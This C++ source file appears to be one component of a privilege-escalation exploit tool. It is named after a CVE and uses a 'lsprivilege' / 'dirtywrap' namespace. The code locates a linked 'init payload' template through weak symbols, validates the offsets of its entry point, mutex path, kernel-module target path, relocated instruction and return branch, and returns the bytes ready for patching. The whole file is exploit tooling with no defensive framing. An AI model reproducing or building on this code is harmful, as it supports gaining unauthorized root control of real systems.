#include "session/backend/cve_2026_145930/init_payload_linked_adapter.hpp"

#include <cstddef>
#include <cstdint>
#include <expected>
#include <limits>
#include <span>

namespace lsprivilege::session::backend::dirtywrap {
    namespace {
        extern "C" {
            extern const unsigned char dirtywrap_init_payload_start[] __attribute__((weak));
            extern const unsigned char dirtywrap_init_entry[] __attribute__((weak));
            extern const unsigned char dirtywrap_init_mutex_path[] __attribute__((weak));
            extern const unsigned char dirtywrap_init_ko_target_path[] __attribute__((weak));
            extern const unsigned char dirtywrap_init_relocated_instruction[] __attribute__((weak));
            extern const unsigned char dirtywrap_init_return_branch[] __attribute__((weak));
            extern const unsigned char dirtywrap_init_payload_end[] __attribute__((weak));
        }

        constexpr std::uint64_t kInstructionSlotSize = 4;

        [[nodiscard]] constexpr bool aligned_4(std::uint64_t value) {
            return (value % kInstructionSlotSize) == 0;
        }

        struct LinkedAddresses final {
            std::uintptr_t start = 0;
            std::uintptr_t entry = 0;
            std::uintptr_t mutex = 0;
            std::uintptr_t ko_target = 0;
            std::uintptr_t relocated = 0;
            std::uintptr_t return_branch = 0;
            std::uintptr_t end = 0;
        };

        [[nodiscard]] bool contains_address(
            const LinkedAddresses &addresses, std::uintptr_t address) noexcept {
            return address >= addresses.start && address <= addresses.end;
        }

        [[nodiscard]] std::uint64_t offset_from_start(
            const LinkedAddresses &addresses, std::uintptr_t address) noexcept {
            return static_cast<std::uint64_t>(address - addresses.start);
        }
    } // namespace

    std::expected<LinkedInitPayloadTemplate, InitPayloadAdapterError>
    read_linked_init_payload_template() noexcept {
        const LinkedAddresses addresses{
            reinterpret_cast<std::uintptr_t>(dirtywrap_init_payload_start),
            reinterpret_cast<std::uintptr_t>(dirtywrap_init_entry),
            reinterpret_cast<std::uintptr_t>(dirtywrap_init_mutex_path),
            reinterpret_cast<std::uintptr_t>(dirtywrap_init_ko_target_path),
            reinterpret_cast<std::uintptr_t>(dirtywrap_init_relocated_instruction),
            reinterpret_cast<std::uintptr_t>(dirtywrap_init_return_branch),
            reinterpret_cast<std::uintptr_t>(dirtywrap_init_payload_end),
        };

        if (addresses.start == 0 || addresses.entry == 0 ||
            addresses.mutex == 0 || addresses.ko_target == 0 ||
            addresses.relocated == 0 || addresses.return_branch == 0 ||
            addresses.end == 0) {
            return std::unexpected(InitPayloadAdapterError::SymbolUnavailable);
        }

        if (addresses.start >= addresses.end ||
            !contains_address(addresses, addresses.entry) ||
            !contains_address(addresses, addresses.mutex) ||
            !contains_address(addresses, addresses.ko_target) ||
            !contains_address(addresses, addresses.relocated) ||
            !contains_address(addresses, addresses.return_branch)) {
            return std::unexpected(InitPayloadAdapterError::InvalidRange);
        }

        const std::uint64_t payload_length =
            static_cast<std::uint64_t>(addresses.end - addresses.start);
        if (payload_length > std::numeric_limits<std::size_t>::max()) {
            return std::unexpected(InitPayloadAdapterError::InvalidRange);
        }

        const std::uint64_t entry_offset =
            offset_from_start(addresses, addresses.entry);
        const std::uint64_t mutex_offset =
            offset_from_start(addresses, addresses.mutex);
        const std::uint64_t ko_target_offset =
            offset_from_start(addresses, addresses.ko_target);
        const std::uint64_t relocated_offset =
            offset_from_start(addresses, addresses.relocated);
        const std::uint64_t return_branch_offset =
            offset_from_start(addresses, addresses.return_branch);

        if (!aligned_4(entry_offset) ||
            entry_offset + kInstructionSlotSize > mutex_offset ||
            mutex_offset >= ko_target_offset ||
            ko_target_offset >= relocated_offset ||
            !aligned_4(relocated_offset) ||
            !aligned_4(return_branch_offset) ||
            relocated_offset + kInstructionSlotSize > return_branch_offset ||
            return_branch_offset + kInstructionSlotSize > payload_length) {
            return std::unexpected(InitPayloadAdapterError::InvalidRange);
        }

        const std::uint64_t mutex_capacity = ko_target_offset - mutex_offset;
        const std::uint64_t ko_target_capacity =
            relocated_offset - ko_target_offset;
        if (mutex_capacity == 0 || ko_target_capacity == 0) {
            return std::unexpected(InitPayloadAdapterError::InvalidRange);
        }

        LinkedInitPayloadTemplate result{};
        result.payload_length = payload_length;
        result.metadata.entry_offset = entry_offset;
        result.metadata.mutex_path_offset = mutex_offset;
        result.metadata.mutex_path_capacity = mutex_capacity;
        result.metadata.ko_target_path_offset = ko_target_offset;
        result.metadata.ko_target_path_capacity = ko_target_capacity;
        result.metadata.relocated_instruction_offset = relocated_offset;
        result.metadata.return_branch_offset = return_branch_offset;
        result.template_bytes = std::span<const std::byte>{
            reinterpret_cast<const std::byte *>(addresses.start),
            static_cast<std::size_t>(payload_length),
        };
        return result;
    }
} // namespace lsprivilege::session::backend::dirtywrap
